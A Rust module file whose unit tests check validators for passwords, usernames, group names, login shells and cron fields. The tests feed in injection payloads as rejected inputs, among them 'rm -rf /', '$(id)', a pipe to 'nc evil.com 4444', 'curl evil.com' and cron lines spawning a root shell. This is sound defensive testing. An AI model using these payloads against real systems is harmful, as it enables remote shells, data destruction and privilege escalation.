pub mod cron;
pub mod hosts;
pub mod info;
pub mod power;
pub mod users;

pub use cron::*;
pub use hosts::*;
pub use info::*;
pub use power::*;
pub use users::*;

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_sec_chpasswd_crlf_rejected() {
        assert!(is_safe_password("P@ssw0rd123!#"));
        assert!(is_safe_password("simple_password"));

        // Attack payloads attempting to inject root password reset via chpasswd
        assert!(!is_safe_password("password\nroot:pwned\n"));
        assert!(!is_safe_password("password\r\nroot:pwned"));
        assert!(!is_safe_password("password\0root:pwned"));
        assert!(!is_safe_password("\n"));
        assert!(!is_safe_password("\r"));
    }

    #[test]
    fn test_sec_system_username_validation() {
        assert!(is_valid_system_username("alice"));
        assert!(is_valid_system_username("bob_123"));
        assert!(is_valid_system_username("deploy-user"));

        // CLI Flag injection attempts
        assert!(!is_valid_system_username("-o"));
        assert!(!is_valid_system_username("--help"));
        assert!(!is_valid_system_username("-u0"));

        // Path / shell metacharacters injection attempts
        assert!(!is_valid_system_username("user;rm -rf /"));
        assert!(!is_valid_system_username("user\nroot"));
        assert!(!is_valid_system_username("user$(id)"));
        assert!(!is_valid_system_username("../user"));
        assert!(!is_valid_system_username(""));
        assert!(!is_valid_system_username("a".repeat(33).as_str()));
    }

    #[test]
    fn test_sec_system_groupname_validation() {
        assert!(is_valid_system_groupname("wheel"));
        assert!(is_valid_system_groupname("docker_users"));
        assert!(is_valid_system_groupname("sudo-group"));

        // CLI Flag injection attempts
        assert!(!is_valid_system_groupname("-g"));
        assert!(!is_valid_system_groupname("--force"));
        assert!(!is_valid_system_groupname("-o"));

        // Special characters injection
        assert!(!is_valid_system_groupname("grp;reboot"));
        assert!(!is_valid_system_groupname("grp\nroot"));
        assert!(!is_valid_system_groupname(""));
        assert!(is_protected_system_group("root"));
        assert!(is_protected_system_group("sudo"));
        assert!(is_protected_system_group("docker"));
        assert!(!is_protected_system_group("e2e_custom_grp"));
    }

    #[test]
    fn test_sec_system_shell_validation() {
        assert!(is_valid_system_shell("/bin/bash"));
        assert!(is_valid_system_shell("/usr/bin/zsh"));
        assert!(is_valid_system_shell("/sbin/nologin"));
        assert!(is_valid_system_shell("/usr/sbin/nologin"));

        // Non-absolute paths or malicious commands
        assert!(!is_valid_system_shell("bash"));
        assert!(!is_valid_system_shell("/bin/bash; rm -rf /"));
        assert!(!is_valid_system_shell("/bin/bash | nc evil.com 4444"));
        assert!(!is_valid_system_shell("/bin/bash $(curl evil.com)"));
        assert!(!is_valid_system_shell("/bin/bash\n/bin/sh"));
        assert!(!is_valid_system_shell(""));
    }

    #[test]
    fn test_cron_schedule_validation() {
        assert!(is_valid_cron_schedule("0 2 * * *"));
        assert!(is_valid_cron_schedule("*/5 0-3 1,15 JAN MON"));
        assert!(is_valid_cron_schedule("@reboot"));
        assert!(is_valid_cron_schedule("@daily"));
        assert!(!is_valid_cron_schedule("0 2 * *"));
        assert!(!is_valid_cron_schedule("0 2 * * * /bin/true"));
        assert!(!is_valid_cron_schedule("@sometimes"));
        assert!(!is_valid_cron_schedule("0 2 * * $(id)"));
        assert!(!is_valid_cron_schedule(""));
    }

    #[test]
    fn test_parse_cron_entry() {
        assert_eq!(
            parse_cron_entry("0 2 * * * /usr/bin/backup --all"),
            Some(("0 2 * * *".to_string(), "/usr/bin/backup --all".to_string()))
        );
        assert_eq!(
            parse_cron_entry("@reboot /opt/start.sh"),
            Some(("@reboot".to_string(), "/opt/start.sh".to_string()))
        );
        assert_eq!(parse_cron_entry("MAILTO=root"), None);
        assert_eq!(parse_cron_entry("not a cron entry at all really"), None);
    }

    #[test]
    fn test_sec_cron_crlf_injection_rejected() {
        assert!(is_safe_cron_field("0 2 * * *"));
        assert!(is_safe_cron_field("/usr/bin/wadm-maintenance --trim"));

        // Attack payloads attempting to inject multiple cron entries or shell commands
        assert!(!is_safe_cron_field("* * * * * root /bin/sh\n"));
        assert!(!is_safe_cron_field(
            "0 0 * * * \r\n * * * * * root /bin/bash"
        ));
        assert!(!is_safe_cron_field("command\0injected"));
        assert!(!is_safe_cron_field(""));
    }
}
